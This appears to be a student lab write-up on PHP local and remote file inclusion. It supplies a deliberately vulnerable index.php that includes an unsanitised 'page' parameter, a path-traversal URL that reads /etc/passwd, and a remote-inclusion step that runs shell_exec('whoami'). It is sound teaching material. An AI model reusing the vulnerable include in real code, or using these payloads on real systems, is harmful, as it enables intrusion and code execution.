# Local File Inclusion

# [Lab Doc](https://github.com/dthomsen116/SEC-480/blob/main/Lab%20Docs/Lab%202.2%20-%20File%20Inclusion%20Vulnerabilities.pdf) and [Sub Doc](https://github.com/dthomsen116/SEC-480/blob/main/Sub%20Docs/Thomsen_2.2.pdf)

## Steps

### 1. Create an index.php file and host it using php -S

Example index.php:

```
<a href="index.php?page=page1.html"><button>page1</button></a><br/>
<a href="index.php?page=page2.html"><button>page2</button></a><br/>
<a href="index.php?page=page3.html"><button>page3</button></a><br/>
<?php
$page = $_GET['page'];
echo "<div>";
if(isset($page))
{
  
  include("$page");
}
else
{
  echo "<p>select a page</p>";
}
echo "</div";
?>
```

### 2. Use `php -S 127.0.0.1:9000` in order to host the webpage. 

### 3. Once On the webpage, you are able to do code execution through the URL i.e. `http://127.0.0.1:9000/index.php?page=../../../../../../etc/passwd`

# Remote File Inclusion

### 1. This is a very similar process however with a few slightly different steps. Do the same as the LFI and host the webpage, but using a modified php.ini file.

<img width="695" alt="image" src="https://github.com/dthomsen116/SEC-480/assets/71229951/fd02e256-a20a-4691-93af-f690cbb8f2e2">

### 2. To execute code, make another php file. The one I used is here for example: `<?php echo shell_exec("whoami"); ?>`

### 3. Host another server on a different port and have it in the directory of the file you are accessing. Then navigate to `http://SERVER1/index.php?page=SERVER2/rfi.php`



